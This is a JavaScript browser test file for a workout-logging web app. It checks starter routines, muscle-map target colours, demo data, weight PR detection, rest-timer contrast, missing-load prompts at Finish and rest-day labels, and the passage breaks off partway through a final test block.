// r29, second round (V, 2026-10-03): the routine a new install starts with
// (decision 114), a new person's muscle map with nothing green before a set,
// targets that do not read as always behind (the radar against each region's
// minimum, the week in progress as under way, one decimal as shown, Muscles
// lines that lead with what the flag is judged on, no Planned chip on Stats,
// lagging only with a stall), demo data that follows the routine and reads
// on target, weight PRs, the rest timer's colour, missing loads at Finish,
// small plates and a lift's own bar, the Content Security Policy in the
// installed build, and one Rest day label on a rest day.
const { open } = require('./h');
const http = require('http');
const fs = require('fs');
const { inlineScripts, scriptHashes } = require('../scripts/markup');
const path = require('path');
const { engine } = require('./h');
const fails = []; const ok = (c, m, x) => { if (!c) { fails.push(m); console.log('FAIL', m, x !== undefined ? JSON.stringify(x) : ''); } else console.log('ok  ', m); };
const wait = ms => new Promise(r => setTimeout(r, ms));
const LB = 0.45359237;
// Since 3.0 the first page's Pick a Routine asks the days a week; All Routines lists every one.
const firstPick = async (page, k) => { await page.evaluate(() => { const L = window.__ironlog; L.ACT.obDays(); L.ACT.obAll(); }); await page.click(`#obPage [data-act="tplPick"][data-k="${k}"]`); await page.click('#modal [data-act="whenAny"]'); await wait(200); };
const sess = (id, date, exId, sets) => ({ id, date, dayIdx: 0, dayId: null, dayName: 'Session', routineId: '', free: true, notes: '', ex: [{ exId, rr: [8, 12], sets: sets.map(([w, r, rir]) => ({ w, r, rir, warm: false })) }] });

(async () => {
  // ---- Decision 114: a new install starts on Upper / lower, 4 days.
  {
    const P = await open('index.html', { touch: true, clock: '2026-10-03T11:30:00', realStarter: true });
    const { page } = P; const ev = (f, a) => page.evaluate(f, a);
    const st = await ev(() => { const L = window.__ironlog; const R = L.state.routines.find(r => r.id === L.state.activeRoutineId); return { n: L.state.routines.length, name: R.name, days: R.days.map(d => d.rest ? 'Rest' : d.name), sig: L.starterSigs().length }; });
    ok(st.n === 1 && st.name === 'Upper / lower, 4 days' && st.days.join(',') === 'Upper A,Lower A,Rest,Upper B,Lower B,Rest,Rest', 'a new install starts on Upper / lower, 4 days', st);
    // Log a workout now keeps the starter as the plan one tap away, and since r34.2 makes Today a blank session,
    // with the default targets: the lifter chose no plan, so neither the streak nor the targets follow one (review, F15).
    const b0 = await ev(() => JSON.stringify(window.__ironlog.state.settings.bands));
    await ev(() => window.__ironlog.ACT.obFree());
    await wait(200);
    const lf = await ev(() => { const L = window.__ironlog; const R = L.state.routines.find(r => r.id === L.state.activeRoutineId); return { name: R.name, draft: !!L.state.draft, free: L.state.settings.todayStart, bands: JSON.stringify(L.state.settings.bands) }; });
    ok(lf.name === 'Upper / lower, 4 days' && lf.draft && lf.free === 'free' && lf.bands === b0, 'Log a Workout Now keeps the starter as the plan, makes Today a blank session, and leaves the default targets', lf);
    ok(!P.errors.length, 'no page errors (starter)', P.errors);
    await P.browser.close();
  }
  {
    // Picking another routine on the first pages replaces the untouched starter,
    // and an install from before r29 still on the six-day starter is replaced too.
    const P = await open('index.html', { touch: true, clock: '2026-10-03T11:30:00', realStarter: true });
    const { page } = P; const ev = (f, a) => page.evaluate(f, a);
    await firstPick(page, 'full3');
    const a = await ev(() => window.__ironlog.state.routines.map(r => r.name));
    ok(a.length === 1 && a[0] === 'Full body, 3 days', 'picking Full body replaces the untouched starter', a);
    await ev(() => { const L = window.__ironlog; const old = L.routineFromTemplate('legacy'); L.state.routines = [old]; L.state.activeRoutineId = old.id; L.state.settings.onboarded = false; L.render(); });
    await firstPick(page, 'ppl6');
    const b = await ev(() => window.__ironlog.state.routines.map(r => r.name));
    ok(b.length === 1 && b[0] === 'Push / pull / legs, 6 days', 'the pre-r29 six-day starter, untouched, is replaced as well', b);
    ok(!P.errors.length, 'no page errors (pick)', P.errors);
    await P.browser.close();
  }

  // ---- A new person who picked a routine: nothing green on the muscle map before a set.
  {
    const P = await open('index.html', { touch: true, clock: '2026-10-03T11:30:00', realStarter: true });
    const { page } = P; const ev = (f, a) => page.evaluate(f, a);
    for (const k of ['ul4', 'full3', 'db3']) {
      const r = await ev(async (k) => {
        const L = window.__ironlog; L.state.settings.onboarded = false; L.state.sessions = []; L.state.settings.bands = JSON.parse(JSON.stringify(L.BANDS)); L.ui.tab = 'today'; L.render(); L.ACT.obDays(); L.ACT.obAll();
        await new Promise(r => setTimeout(r, 50)); document.querySelector(`#obPage [data-act="tplPick"][data-k="${k}"]`).click(); await new Promise(r => setTimeout(r, 50)); document.querySelector('#modal [data-act="whenAny"]').click(); await new Promise(r => setTimeout(r, 50));
        L.ui.folds['today:map'] = true; L.render();
        const card = document.querySelector('#view > [data-mkey="map"]');
        const cls = [...card.querySelectorAll('.mm')].map(g => [...g.classList].find(c => c.startsWith('st-')));
        const zeroMin = Object.entries(L.state.settings.bands).filter(([m, b]) => b[0] === 0 && !L.TRACK_ONLY.has(m)).map(([m]) => m);
        return { green: cls.filter(c => c === 'st-in' || c === 'st-over').length, amber: cls.filter(c => c === 'st-under').length, legend: card.querySelector('.bm-legend').innerText.replace(/\s+/g, ' '), sub: card.querySelector('.sec-s') ? card.querySelector('.sec-s').innerText : '', zeroMin };
      }, k);
      ok(r.green === 0 && r.amber === 0 && /Not Yet –/.test(r.legend) && /On Target –/.test(r.legend) && !/\d/.test(r.legend), `${k}: before any set the map has no green and no amber, everything Not yet, counts shown as a dash before anything is logged (r34)${r.zeroMin.length ? ' (with ' + r.zeroMin.length + ' minimums at 0)' : ''}`, r);
    }
    // muscleStatus: a minimum of 0 with no sets is none, not on target, and never low.
    const ms = await ev(() => { const L = window.__ironlog; const b = L.state.settings.bands; const k = Object.keys(b).find(m => !L.TRACK_ONLY.has(m)); const keep = b[k]; b[k] = [0, 10]; const a = L.muscleStatus({})[k]; const c = L.muscleStatus({ [k]: 1 })[k]; b[k] = keep; return { a: a.st, c: c.st }; });
    ok(ms.a === 'none' && ms.c === 'in', 'a minimum of 0: no sets reads none (grey), one set reads on target', ms);
    ok(!P.errors.length, 'no page errors (map)', P.errors);
    await P.browser.close();
  }

  // ---- Targets that do not read as always behind.
  {
    const P = await open('index.html', { touch: true, clock: '2026-10-03T11:30:00' });
    const { page } = P; const ev = (f, a) => page.evaluate(f, a);
    const pr = await ev(() => { const L = window.__ironlog; const s = L.state.settings; s.ownTargets = ['chest']; L.invalidate(); const st = v => L.muscleStatus({ chest: v }).chest.st;
      const own = [9.06, 9.04, 20.04, 20.06].map(st); delete s.ownTargets; L.invalidate(); return { own, app: [20.06, 30.04, 30.06].map(st) }; });
    ok(pr.own.join() === 'in,under,in,over', 'below is a whole set short or more, and both are judged at the one decimal shown: on a target of 10 to 20 typed, 9.06 is not under, 9.04 is, 20.04 is not over, 20.06 is', pr);
    ok(pr.app.join() === 'in,in,over', 'on a target that follows the plan, over is past 30 a week, not the top of the usual range', pr);
    // The week in progress: short of the minimum is under way, not below.
    const wk = await ev(() => { const L = window.__ironlog; const s = L.muscleStatus({ chest: 4 }, true), a = L.muscleStatus({ chest: 4 }); return { wk: s.chest.st, avg: a.chest.st }; });
    ok(wk.wk === 'part' && wk.avg === 'under', 'the same 4 sets of chest: under way during the week, below target on an average', wk);
    // The radar against each region's minimum.
    const rb = await ev(() => { const L = window.__ironlog; const b = L.state.settings.bands; const reg = L.regionBalance({ chest: b.chest[0] }); const c = reg.find(x => x.label === 'Chest'); return { pct: Math.round(c.pct), lo: c.lo, got: c.got }; });
    ok(rb.pct === 100 && rb.lo > 0 && rb.got === rb.lo, 'a region at exactly its minimum is 100% of it, on target', rb);
    // A logged week: the radar headline counts regions on target; Muscles leads with the average.
    await ev(() => {
      const L = window.__ironlog; L.state.settings.onboarded = true;
      // Four full weeks of the same session: chest at 8 hard sets a week (under 10), back at 12.
      const out = [];
      for (let k = 1; k <= 4; k++) { const d = new Date(2026, 9, 3 - 7 * k - 4); const ds = d.toISOString().slice(0, 10);
        out.push({ id: 'w' + k, date: ds, dayIdx: 0, dayId: null, dayName: 'A', routineId: '', free: true, notes: '', ex: [{ exId: 'bench', rr: [8, 12], sets: Array.from({ length: 8 }, () => ({ w: 80, r: 8, rir: 2, warm: false })) }, { exId: 'latPulldown', rr: [8, 12], sets: Array.from({ length: 12 }, () => ({ w: 60, r: 10, rir: 2, warm: false })) }] }); }
      L.state.sessions = out; L.invalidate(); L.ui.tab = 'dash'; L.ui.folds['dash:volume'] = true; L.render();
    });
    await wait(400);
    // Muscles (2.90): the radar, a bar a muscle over the same weeks, and one thing to do, the muscle furthest under its target.
    const v = await ev(() => { const L = window.__ironlog; const vol = document.querySelector('#view > [data-mkey="volume"]'); const ch = window.Chart.getChart(document.getElementById('chRadar'));
      const row = [...vol.querySelectorAll('.mrow')].find(d => /^Chest/.test(d.children[0] ? d.children[0].innerText : ''));
      const a = L.actualAvg4(), st = L.muscleStatus(a); const gaps = Object.keys(st).filter(m => st[m].st === 'under').map(m => [m, L.targetNow(m).lo - (a[m] || 0)]).sort((x, y) => y[1] - x[1]);
      const c = L.coach(), k = gaps[0] ? L.setsAdvice(a, { m: gaps[0][0], got: a[gaps[0][0]] || 0 }).k : null;
      return { kind: k, head: c.head, said: c.said, act: (document.getElementById('dashSummary') || {}).innerText || '', furthest: gaps[0] ? [L.ML[gaps[0][0]], L.targetNow(gaps[0][0]).lo, a[gaps[0][0]] || 0] : null, chips: vol.querySelectorAll('.chips').length, segs: vol.querySelectorAll('.seg').length, weeks: [...vol.querySelectorAll('[data-act="regionWk"]')].map(b => b.textContent).join(), planned: /Planned/.test(vol.textContent), ring: ch.data.datasets[1].label, chestRow: row ? row.innerText.replace(/\s+/g, ' ') : null, chestUnder: !!(row && row.querySelector('.fill.under')), tags: [...vol.querySelectorAll('.tag')].map(t => t.innerText) }; });
    // Since 3.0 the one thing to do is Stats' Where to Focus: the muscle, the sets it needs a week and what it gets now.
    const n1 = x => Math.round(x * 10) / 10;
    ok(v.furthest && new RegExp(`Get ${v.furthest[0].toLowerCase()} to ${n1(v.furthest[1])} sets? a week You're at ${n1(v.furthest[2])} weekly sets? lately\\. `).test(v.act.replace(/\s+/g, ' ')), 'Muscles names one thing to do: the muscle furthest short, in sets', v);
    // The coach on this muscle: the planned workouts first (1 of 6 done a week), in the coach's own headline and words.
    const one = x => String(x || '').replace(/\*\*/g, '').replace(/\s+/g, ' ');
    ok(v.kind === 'workouts' && /Hit all your planned workouts first: /.test(one(v.said)) && one(v.act).includes(one(v.head)) && one(v.act).includes(one(v.said)), 'and what to do is the coach\'s own advice for it', v);
    ok(v.ring === 'Minimum 100%' && v.segs === 1 && v.chips === 0 && v.weeks === '2 Weeks,3 Weeks' && !v.planned, 'the ring is the minimum, and Muscles\' one switch is its weeks (no Planned chip: the plan is on Plan)', v);
    ok(v.chestUnder && /^Chest 8 \/ 10-20$/.test(v.chestRow), 'chest\'s bar is its average, under its 10 to 20 target', v.chestRow);
    ok(!v.tags.some(t => /logged and planned|Below target, logged/i.test(t)), 'no tag of logged or planned', v.tags);
    const vm = await ev(() => !window.__ironlog.ACT.volMode);
    ok(vm, 'Volume has no modes any more, so none can come back (2.90)', vm);
    // This week while it is going: the rows are under way.
    const tw = await ev(() => { const L = window.__ironlog; L.state.sessions.push({ id: 'now', date: '2026-09-28', dayIdx: 0, dayId: null, dayName: 'A', routineId: '', free: true, notes: '', ex: [{ exId: 'bench', rr: [8, 12], sets: [{ w: 80, r: 8, rir: 2, warm: false }, { w: 80, r: 8, rir: 2, warm: false }] }] }); L.invalidate(); L.ui.tab = 'today'; L.ui.mapSrc = 'week'; L.ui.folds['today:map'] = true; L.render();
      return { part: document.querySelectorAll('#view .mm.st-part').length, under: document.querySelectorAll('#view .mm.st-under').length }; });
    ok(tw.part > 0 && tw.under === 0, 'this week while it is going, on the map, shows short of the minimum as under way, not amber', tw);
    ok(!P.errors.length, 'no page errors (targets)', P.errors);
    await P.browser.close();
  }

  // ---- A muscle's strength in a word: rising, no gain, or down, from its lifts' own words.
  {
    const P = await open('index.html', { clock: '2026-10-03T11:30:00' });
    const { page } = P; const ev = (f, a) => page.evaluate(f, a);
    const r = await ev(() => {
      const L = window.__ironlog; const S = (id, d, ex, w, r) => ({ id, date: d, dayIdx: 0, dayId: null, dayName: 'A', routineId: '', free: true, notes: '', ex: [{ exId: ex, rr: [8, 12], sets: [{ w, r, rir: 1, warm: false }, { w, r, rir: 1, warm: false }] }] });
      const days = [-63, -56, -49, -42, -35, -28, -21, -14, -7].map(k => { const d = new Date(2026, 9, 3 + k); return d.toISOString().slice(0, 10); });
      // Chest and lats rising, quads and biceps the same week after week, and so are calves, on 16 reps, where no 1RM is stated.
      L.state.sessions = days.flatMap((d, i) => [S('c' + i, d, 'bench', 80 + i * 1.5, 8), S('l' + i, d, 'latPulldown', 60 + i * 1.5, 10), S('q' + i, d, 'hackSquat', 100, 8), S('b' + i, d, 'preacher', 30, 10), S('k' + i, d, 'standCalf', 100, 16)]);
      L.invalidate(); const I = L.IDX();
      return { scores: Object.fromEntries(I.scores.map(s => [s.m, s.word])), lift: Object.fromEntries(Object.entries(I.exStats).map(([k, s]) => [k, s.trend && s.trend.word])) };
    });
    ok(r.lift.hackSquat === 'flat' && r.scores.quads === 'flat', 'the same for eight weeks: the lift shows no gain, and so does its muscle', r);
    ok(r.scores.chest === 'up' && r.scores.lats === 'up', 'lifts going up: their muscles are rising', r.scores);
    ok(r.lift.standCalf === 'flat' && r.scores.calves === 'flat', 'high-rep work is read the same way, at any number of reps', r);
    await P.browser.close();
  }

  // ---- Demo data: a lifter who follows the routine.
  {
    for (const k of ['ul4', 'full3', 'full3t', 'full2', 'ppl6', 'split5', 'str5', 'db3', 'onemuscle']) {
      const P = await open('index.html', { touch: true, clock: '2026-10-03T11:30:00', realStarter: true });
      const { page } = P; const ev = (f, a) => page.evaluate(f, a);
      await ev((k) => { const L = window.__ironlog; const r = L.routineFromTemplate(k); L.state.routines = [r]; L.state.activeRoutineId = r.id; L.ACT.demoLoad(); }, k);
      await page.click('[data-act="mOk"]'); await wait(200);
      const d = await ev(() => { const L = window.__ironlog; const I = L.IDX(); const reg = L.regionBalance(L.actualAvg4());
        const mus = L.muscleStatus(L.actualAvg4()); const t = new Date(2026, 9, 3).toISOString().slice(0, 10);
        return { n: L.state.sessions.length, today: L.state.sessions.some(s => s.date === '2026-10-03'), lag: I.scores.filter(s => s.word === 'down').map(s => s.m), low: reg.filter(x => x.ms.length && x.ms.every(m => mus[m].by) && x.pct < 100).map(x => x.label), under: Object.entries(mus).filter(([m, x]) => x.st === 'under').map(([m]) => m), coach: L.coach().text, tone: L.coach().tone, prs: I.prs.length, moving: Object.values(I.exStats).filter(s => s.trend && s.trend.word === 'up').length, falling: Object.values(I.exStats).filter(s => s.trend && s.trend.word === 'down').length }; });
      // Since 2.90 (NEW-320, V 2026-12-13) the demo is an intermediate's log: most lifts hold between steps, so few read as up.
      ok(d.n > (k === 'full2' ? 12 : 20) && !d.today && !d.low.length && !d.under.length && d.prs > 5 && d.moving >= 1 && d.falling <= 1 && d.coach.length > 0, `${k}: the demo has every session done, today open, every muscle at its target, lifts moving and PRs set, as a lifter who follows the routine`, d);
      // Clearing it on a first run puts the default targets back.
      const back = await ev(() => { const L = window.__ironlog; L.ACT.demoClear(); return JSON.stringify(L.state.settings.bands) === JSON.stringify(L.BANDS); });
      ok(back, `${k}: clearing the demo on a first run puts the default targets back`);
      ok(!P.errors.length, `no page errors (demo ${k})`, P.errors);
      await P.browser.close();
    }
  }

  // ---- Weight PRs.
  {
    const P = await open('index.html', { touch: true, clock: '2026-10-03T11:30:00' });
    const { page } = P; const ev = (f, a) => page.evaluate(f, a);
    const r = await ev(() => {
      const L = window.__ironlog; const S = (id, d, w, r, rir) => ({ id, date: d, dayIdx: 0, dayId: null, dayName: 'A', routineId: '', free: true, notes: '', ex: [{ exId: 'bench', rr: [8, 12], sets: [{ w, r, rir, warm: false }] }] });
      L.state.sessions = [S('a', '2026-09-20', 100, 8, 2), S('b', '2026-09-27', 100, 6, 2)]; L.invalidate();
      const live = (w, r, rir) => L.livePR('bench', { w, r, rir, done: true, warm: false }, '2026-10-03');
      return { heavier: live(102.5, 8, 2), heavierFewer: live(102.5, 3, 2), moreReps: live(100, 9, 2), same: live(100, 8, 2), lighterMore: live(90, 12, 2) };
    });
    // r32: a heavier set is announced only when it is stronger than ever; 102.5 x 3 after 100 x 8 is not.
    ok(r.heavier === 'Weight PR' && r.heavierFewer === null, 'a set heavier than any before is a weight PR when it is also the strongest; heavier with far fewer reps is not announced', r);
    ok(r.moreReps !== 'Weight PR' && r.moreReps && r.same === null, 'the same weight with more reps is not a weight PR; the same set again is no PR', r);
    // The PR list: a heavier set that also beat the estimate is one weight PR that notes it.
    const f = await ev(() => { const L = window.__ironlog; L.state.sessions.push({ id: 'c', date: '2026-10-01', dayIdx: 0, dayId: null, dayName: 'A', routineId: '', free: true, notes: '', ex: [{ exId: 'bench', rr: [8, 12], sets: [{ w: 105, r: 8, rir: 2, warm: false }] }] }); L.invalidate();
      const p = L.IDX().prs.filter(x => x.exId === 'bench' && x.date === '2026-10-01'); L.ui.tab = 'dash'; L.ui.folds['dash:records'] = true; L.render();
      const list = [...document.querySelectorAll('#sec-records .nav .a > span')].map(t => t.innerText).filter(t => /PR|estimate/i.test(t)); return { p, list, all: document.getElementById('sec-records').textContent }; });
    ok(f.p.length === 1 && f.p[0].type === 'Weight PR' && f.p[0].value != null && f.p[0].prevW === 100, 'one PR for the session: Weight PR, with the new best estimate and the old heaviest kept', f.p);
    ok(f.list.includes('Weight PR · Oct 1') && !/e1RM/i.test(f.all), 'the PR list says Weight PR and Best estimate, never e1RM', f.list);
    // Live in a session: the toast names the weight PR and the estimate it set.
    await ev(() => { const L = window.__ironlog; L.state.sessions = L.state.sessions.filter(s => s.id !== 'c'); L.invalidate(); L.state.settings.onboarded = true; L.ACT.startFree(); L.ACT.mClose();
      const d = L.state.draft; d.ex = [L.newBlock ? L.newBlock('bench', { sets: 1, repMin: 6, repMax: 10, rir: 2, rest: 0 }) : null].filter(Boolean); L.render(); });
    const hasBlock = await ev(() => { const d = window.__ironlog.state.draft; return !!(d && d.ex.length); });
    if (hasBlock) {
      await ev(() => { const L = window.__ironlog; const b = L.state.draft.ex[0]; b.sets[0].w = 105; b.sets[0].r = 8; b.sets[0].rir = 2; L.render(); });
      await page.click('[data-act="sDone"][data-b="0"][data-s="0"]'); await wait(150);
      const t = await ev(() => document.getElementById('toast').innerText);
      ok(/^Weight PR: Barbell Bench Press, .*\. Heaviest before .*, best estimate now \d+$/.test(t), 'the toast says Weight PR, what it beat, and the new best estimate', t);
    } else ok(false, 'could not build a session block for the toast check');
    ok(!P.errors.length, 'no page errors (PRs)', P.errors);
    await P.browser.close();
  }

  // ---- The rest timer stands out, with white text at 4.5:1 on every accent, and a bar that empties. Since r71 that is
  // the compact pill's look (the rule it was made for, r29); the rest card V approved on 2026-11-03 (364 b-1) is the
  // page's surface, standing apart by its border, its shadow and the accent's ring, and is held to that below.
  {
    const lum = c => { const v = c.map(x => x <= 0.03928 ? x / 12.92 : ((x + 0.055) / 1.055) ** 2.4); return 0.2126 * v[0] + 0.7152 * v[1] + 0.0722 * v[2]; };
    const parse = s => { let m = s.match(/color\(srgb ([\d.]+) ([\d.]+) ([\d.]+)/); if (m) return m.slice(1, 4).map(Number); m = s.match(/rgba?\((\d+), (\d+), (\d+)/); return m ? m.slice(1, 4).map(x => x / 255) : null; };
    for (const [acc, dark] of [['blue', true], ['volt', true], ['ember', true], ['pink', true], ['pink', false], ['blue', false], ['violet', true], ['violet', false], ['cyan', true], ['cyan', false], ['red', true], ['red', false]]) {
      const P = await open('index.html', { touch: true, dark, clock: '2026-10-03T11:30:00' });
      const { page } = P; const ev = (f, a) => page.evaluate(f, a);
      await ev(([acc, dark]) => { const L = window.__ironlog; L.state.settings.onboarded = true; L.state.settings.timerCompact = true; L.state.settings.accent = acc; L.state.settings.theme = dark ? 'dark' : 'light'; L.render(); L.timer && 0; }, [acc, dark]);
      await ev(() => { document.documentElement.dataset.accent = window.__ironlog.state.settings.accent; });
      const r = await ev(async () => { const L = window.__ironlog; L.ACT.startFree(); await new Promise(r => setTimeout(r, 50));
        const t = document.getElementById('timer'); t.hidden = false; return null; });
      // Start a 90 s rest through the real path.
      await ev(() => { const L = window.__ironlog; L.timer.end = 0; });
      await ev(() => { const el = document.getElementById('timer'); el.hidden = true; });
      await ev(() => window.__ironlog.ACT.tAdd());
      await wait(300);
      const c = await ev(() => { const t = document.getElementById('timer'); const cs = getComputedStyle(t); const stops = [...cs.backgroundImage.matchAll(/color\(srgb [\d. ]+\)|rgba?\([^)]+\)/g)].map(m => m[0]); return { stops, bg: getComputedStyle(document.body).backgroundColor, color: cs.color, tv: (t.querySelector('[data-t="v"]') || {}).textContent, done: t.classList.contains('done') }; });
      const fg = parse(c.color); const worst = Math.min(...c.stops.map(s => { const b = parse(s); return (Math.max(lum(fg), lum(b)) + 0.05) / (Math.min(lum(fg), lum(b)) + 0.05); }));
      const page_ = parse(c.bg); const dock = parse(c.stops[0]); const dist = Math.hypot(...dock.map((x, i) => x - page_[i]));
      ok(c.stops.length >= 2 && worst >= 4.5 && dist > 0.15 && !c.done && /^0:1[45]$/.test(c.tv || ''), `${acc}${dark ? ' dark' : ' light'}: the running compact timer is a tint of the accent, apart from the page, white text at ${worst.toFixed(2)}:1, its rest's time shown from the start`, c);
      await ev(() => { window.__ironlog.timer.end = Date.now() + 5000; }); await wait(400);
      // The compact pill shows the time alone (no bar since 2.75, when a bar every mode hid was taken out, the full review's P-4).
      const tv2 = await ev(() => document.getElementById('timer').querySelector('[data-t="v"]').textContent);
      ok(/^0:0[45]$/.test(tv2), `${acc}: the compact timer's time runs down with the rest`, tv2);
      // The rest card (r71): its time and the accent's Skip readable on it at 4.5:1, the accent's ring at 3:1, a border
      // and a shadow setting it apart from the page, and the ring emptying as the rest runs down.
      await ev(() => { const L = window.__ironlog; L.ACT.tStop(); L.state.settings.timerCompact = false; L.timer.end = 0; L.ACT.tAdd(); });
      await wait(300);
      const k = await ev(() => { const t = document.getElementById('timer'), cs = getComputedStyle(t), v = t.querySelector('[data-t="v"]'), sk = t.querySelector('[data-act="tStop"]'), rg = t.querySelector('[data-t="p"]'); const pr = document.createElement('i'); pr.style.color = 'var(--volt)'; document.body.appendChild(pr); const volt = getComputedStyle(pr).color; pr.remove(); return { bg: cs.backgroundColor, border: cs.borderTopColor, bw: parseFloat(cs.borderTopWidth), shadow: cs.boxShadow, time: getComputedStyle(v).color, skip: getComputedStyle(sk).color, ring: getComputedStyle(rg).stroke, volt, dash: rg.getAttribute('stroke-dasharray') }; });
      const cr = (a, b) => { const x = lum(parse(a)), y = lum(parse(b)); return (Math.max(x, y) + 0.05) / (Math.min(x, y) + 0.05); };
      /* The ring was drawn in the accent, as approved on 2026-11-03; since 2.33 it is drawn with the progress gradient
         (V, 2026-11-07, ST-3: the gradient on the rest timer), the same in every accent, held by tests/r79.js section 3.
         A ring's faintness on a light card is NEW-61, V's call, so it is not held to 3:1 here. */
      ok(cr(k.time, k.bg) >= 4.5 && cr(k.skip, k.bg) >= 4.5 && /url\(.*#holoG.*\)/.test(k.ring) && k.bw >= 1 && k.shadow !== 'none' && parseFloat(k.dash) > 90, `${acc}${dark ? ' dark' : ' light'}: the rest card's time at ${cr(k.time, k.bg).toFixed(2)}:1, Skip at ${cr(k.skip, k.bg).toFixed(2)}:1, the ring drawn with the progress gradient, a border and a shadow, full at the start`, k);
      await ev(() => { window.__ironlog.timer.end = Date.now() + 5000; }); await wait(400);
      const d2 = await ev(() => parseFloat(document.querySelector('#timer [data-t="p"]').getAttribute('stroke-dasharray')));
      ok(d2 < 50, `${acc}: the card's ring empties as the rest runs down`, d2);
      await P.browser.close();
    }
  }

  // ---- Missing loads at Finish: asked to add them first.
  {
    const P = await open('index.html', { touch: true, clock: '2026-10-03T11:30:00' });
    const { page } = P; const ev = (f, a) => page.evaluate(f, a);
    await ev(() => { const L = window.__ironlog; L.state.settings.onboarded = true; L.ui.tab = 'today'; L.render(); document.querySelector('.hero [data-act="startSession"]').click(); });
    await wait(200);
    /* A set ticked with no weight, as a build before r60 or another phone left it: since r60 a tick on this screen
       waits for the weight (PENDING 344; tests/r60.js section 4), and Finish's question stays the net for such a set. */
    await ev(() => { const L = window.__ironlog; const b = L.state.draft.ex[0]; b.sets[0].w = null; b.sw = null; b.sets[0].r = 8; b.sets[0].done = true; L.saveNow(); L.render(); });
    await wait(100);
    // Since 3.0 Complete Workout opens its sheet: the lift's row says what its set can't be and offers Add Weight.
    await page.click('#view [data-act="finish"]'); await wait(100);
    const m = await ev(() => { const x = document.querySelector('#modal .sheet'); return x && { title: x.querySelector('h3').innerText, add: [...x.querySelector('ul.rv li').querySelectorAll('[data-act="finWeight"]')].map(b => b.innerText).join(), save: x.querySelector('[data-act="finSave"]').innerText, body: x.querySelector('ul.rv li').innerText.replace(/\s+/g, ' ') }; });
    ok(m && m.title === 'Complete Workout' && m.add === 'Add Weight' && m.save === 'Save 1 Set' && /No weight on 1 set, so it can't be a PR/.test(m.body), 'Finish with a set ticked and no weight asks to add it first', m);
    await page.click('#modal [data-act="finWeight"]'); await wait(200);
    const f = await ev(() => { const a = document.activeElement; return { saved: window.__ironlog.state.sessions.length, focus: a && a.dataset ? a.dataset.f + a.dataset.b + a.dataset.s : null, need: a && a.classList.contains('need') }; });
    ok(f.saved === 0 && f.focus === 'w00' && f.need, 'Add loads saves nothing and puts the cursor in that load, outlined', f);
    await page.click('#view [data-act="finish"]'); await wait(100);
    await page.click('#modal [data-act="finSave"]'); await wait(300);
    const s = await ev(() => window.__ironlog.state.sessions.length);
    ok(s === 1, 'Save anyway saves the session', s);
    ok(!P.errors.length, 'no page errors (missing loads)', P.errors);
    await P.browser.close();
  }

  // ---- Small plates and a lift's own bar. The plates line (plateText) and the Small plates toggle are gone (2.42, NEW-103: V removed the plates line and its Small plates toggle; tests/r88.js holds that neither is drawn); the
  // saved setting and a lift's own bar stay, so their checks do.
  {
    const P = await open('index.html', { touch: true, clock: '2026-10-03T11:30:00' });
    const { page } = P; const ev = (f, a) => page.evaluate(f, a);
    const r = await ev(() => {
      const L = window.__ironlog; const LB = 0.45359237;
      L.state.settings.smallPlates = true;
      const n1 = L.normalize(JSON.parse(JSON.stringify(L.state))).settings.smallPlates;
      delete L.state.settings.smallPlates; const n2 = 'smallPlates' in L.normalize(JSON.parse(JSON.stringify(L.state))).settings;
      // A trap bar of 55 lb on a deadlift.
      const ex = L.state.exercises.find(e => e.id === 'rackPull') || L.state.exercises.find(e => e.equip === 'barbell');
      ex.barKg = 55 * LB;
      const kept = L.normalize(JSON.parse(JSON.stringify(L.state))).exercises.find(e => e.id === ex.id).barKg;
      const other = L.normalize(JSON.parse(JSON.stringify(L.state))).exercises.find(e => e.id === 'bench');
      return { n1, n2, kept: Math.round(kept / LB), noBar: !('barKg' in other) || other.barKg === undefined };
    });
    ok(r.n1 === true && r.n2 === false, 'small plates are saved only when on', r);
    ok(r.kept === 55 && r.noBar, 'a lift keeps its own bar; others have none set', r);
    // The deload floor is the lift's own bar.
    const fl = await ev(() => { const L = window.__ironlog; const LB = 0.45359237; const ex = L.state.exercises.find(e => e.id === 'ezCurl'); ex.barKg = 25 * LB; const w = L.lighterLoad(ex, { inc: 5 * LB }, 30 * LB, 10 * LB); return Math.round(w / LB); });
    ok(fl === 25, 'a curl on a 25 lb EZ bar never deloads under the bar', fl);
    // Settings and the editor show them.
    await ev(() => { const L = window.__ironlog; L.state.settings.onboarded = true; L.ui.tab = 'settings'; L.render(); document.querySelectorAll('#view details').forEach(d => d.open = true); });
    await ev(() => { const L = window.__ironlog; L.ACT.exEdit({ dataset: { ex: 'bench' } }); document.querySelectorAll('#modal details').forEach(d => d.open = true); });
    const ed = await ev(() => !!document.querySelector('[data-ebind="barRaw"]'));
    ok(ed, 'the exercise editor has Bar for This Lift on a barbell lift');
    ok(!P.errors.length, 'no page errors (plates)', P.errors);
    await P.browser.close();
  }

  // ---- One Rest day label on a rest day in Plan.
  {
    const P = await open('index.html', { touch: true, clock: '2026-10-03T11:30:00', realStarter: true });
    const { page } = P; const ev = (f, a) => page.evaluate(f, a);
    const n = await ev(() => { const L = window.__ironlog; L.state.settings.onboarded = true; L.ui.tab = 'program'; L.ui.folds['program:days'] = true; L.render(); const R = L.state.routines.find(r => r.id === L.state.activeRoutineId); return { rest: R.days.filter(d => d.rest).length, marks: [...document.querySelectorAll('#view .w7 button.off')].map(d => d.innerText.replace(/\s+/g, ' ').trim()), all: document.getElementById('view').innerText.replace(/\s+/g, ' ') }; });
    // Since 3.0 a rest day is a box in the week's strip: its place and the one word.
    ok(n.rest === 3 && n.marks.length === n.rest && n.marks.every(x => /^\d+ Rest$/.test(x)) && !/Rest day Rest day|Rest Rest/i.test(n.all), 'a rest day says Rest day once, on its checkbox', n);
    await P.browser.close();
  }

  // ---- The independent review's fixes, each checked.
  {
    const P = await open('index.html', { touch: true, clock: '2026-10-03T11:30:00' });
    const { page } = P; const ev = (f, a) => page.evaluate(f, a);
    // 1. The rest keeps its length across a reload: the full card's ring, or the compact pill's time.
    await ev(() => { const L = window.__ironlog; L.state.settings.onboarded = true; L.ui.tab = 'today'; L.render(); document.querySelector('.hero [data-act="startSession"]').click(); });
    await wait(200);
    await ev(() => { const L = window.__ironlog; L.timer.end = 0; L.ACT.tAdd(); L.ACT.tAdd(); L.ACT.tAdd(); L.ACT.tAdd(); });
    await wait(200);
    await ev(() => { const t = window.__ironlog.timer; t.end = Date.now() + 15000; t.total = 60; window.__ironlog.saveNow(); localStorage.setItem(window.__ironlog.KEY + '.timer', String(t.end)); localStorage.setItem(window.__ironlog.KEY + '.timerLen', '60'); });
